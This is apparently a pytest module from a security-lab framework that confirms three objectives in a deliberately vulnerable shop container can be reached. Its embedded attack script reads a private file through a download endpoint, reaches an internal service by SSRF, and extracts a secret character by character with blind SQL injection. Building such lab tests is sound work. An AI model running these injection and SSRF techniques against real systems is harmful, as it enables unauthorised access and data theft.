"""M2.7: labshop objectives 4-6 are reachable through the gate (FR-TGT-2, FR-JDG-2).

A private file served by a careless download endpoint, an internal-only service reached by SSRF,
and a secret no API returns that is taken char by char through blind SQL injection -- the last
exercises the judge's rule for a capture that never appears whole in a response.
"""

import json
import subprocess
from pathlib import Path

from purplebox.core.lab import ensure_env
from purplebox.targets.flags import flags_for

ROOT = Path(__file__).parent.parent.parent.parent
COMPOSE = ["docker", "compose"]
SEED = 1
DSN = "postgresql://shop:shoppw@db:5432/shop"
IDS = ["private-file-read", "ssrf-internal-service", "blind-sqli-secret"]
FLAGS = flags_for(SEED, IDS)

_SEED_CALL = (
    "import urllib.request,os,sys\n"
    "body=sys.stdin.buffer.read()\n"
    "req=urllib.request.Request('http://seeder:9200/plant',data=body,method='POST',headers={\n"
    "    'Authorization':'Bearer '+os.environ['SEEDER_CONTROL_TOKEN'],'Content-Type':'application/json'})\n"
    "sys.stdout.write(urllib.request.urlopen(req,timeout=10).read().decode())\n"
)
_HOOKS = {
    "private-file-read": {"hook": {"type": "file", "service": "target", "path": "/private/secret.txt"}},
    "ssrf-internal-service": {
        "hook": {"type": "service", "service": "labshop-internal", "port": 8000, "path": "/flag"}
    },
    "blind-sqli-secret": {
        "hook": {
            "type": "sql",
            "service": "db",
            "statement": "INSERT INTO secrets (key, value) VALUES ('blind', {{flag}}) "
            "ON CONFLICT (key) DO UPDATE SET value = {{flag}}",
            "read_back": "SELECT value FROM secrets WHERE key = 'blind' AND value = {{flag}}",
        },
        "dsn": DSN,
    },
}

_ATTACK = (
    "import httpx,json\n"
    "c=httpx.Client(base_url='http://gate:8080',timeout=10)\n"
    "o5=c.get('/api/files',params={'name':'private/secret.txt'}).json().get('content')\n"
    "o4=c.get('/api/preview',params={'url':'http://labshop-internal:8000/flag'}).json().get('body')\n"
    "def found(cond):\n"
    "    return c.get('/api/lookup',params={'name':\"' OR (\"+cond+\") -- \"}).json()['found']\n"
    "n=next(k for k in range(1,80) if found(\"(SELECT length(value) FROM secrets WHERE key='blind')=\"+str(k)))\n"
    "chars=[]\n"
    "for i in range(1,n+1):\n"
    "    lo,hi=32,126\n"
    "    while lo<hi:\n"
    "        mid=(lo+hi)//2\n"
    '        q="(SELECT ascii(substr(value,"+str(i)+",1)) FROM secrets WHERE key=\'blind\')>"+str(mid)\n'
    "        lo,hi=(mid+1,hi) if found(q) else (lo,mid)\n"
    "    chars.append(chr(lo))\n"
    "print(json.dumps({'private-file-read':o5,'ssrf-internal-service':o4,'blind-sqli-secret':''.join(chars)}))\n"
)
_CAPTURED: dict[str, str] = {}


def _plant(objective: str) -> None:
    body = {"flag": FLAGS[objective], **_HOOKS[objective]}
    done = subprocess.run(
        [*COMPOSE, "exec", "-T", "controller", "python3", "-c", _SEED_CALL],
        input=json.dumps(body),
        cwd=ROOT,
        capture_output=True,
        text=True,
        timeout=40,
    )
    assert json.loads(done.stdout) == {"planted": True}, done.stdout


def setup_module(module: object) -> None:
    ensure_env(ROOT / ".env")
    subprocess.run([*COMPOSE, "up", "-d", "--wait"], cwd=ROOT, check=True, capture_output=True, timeout=600)
    for objective in IDS:
        _plant(objective)
    done = subprocess.run(
        [*COMPOSE, "exec", "-T", "runner", "python3", "-c", _ATTACK],
        cwd=ROOT,
        capture_output=True,
        text=True,
        timeout=120,
    )
    assert done.returncode == 0, done.stderr  # show why the capture script failed, not an empty-output error
    _CAPTURED.update(json.loads(done.stdout.strip().splitlines()[-1]))


def test_a_private_file_is_served_by_the_download_endpoint():
    assert _CAPTURED["private-file-read"] == FLAGS["private-file-read"]


def test_an_internal_service_is_reached_by_ssrf():
    assert _CAPTURED["ssrf-internal-service"] == FLAGS["ssrf-internal-service"]


def test_a_hidden_secret_is_taken_by_blind_sql_injection():
    assert _CAPTURED["blind-sqli-secret"] == FLAGS["blind-sqli-secret"]
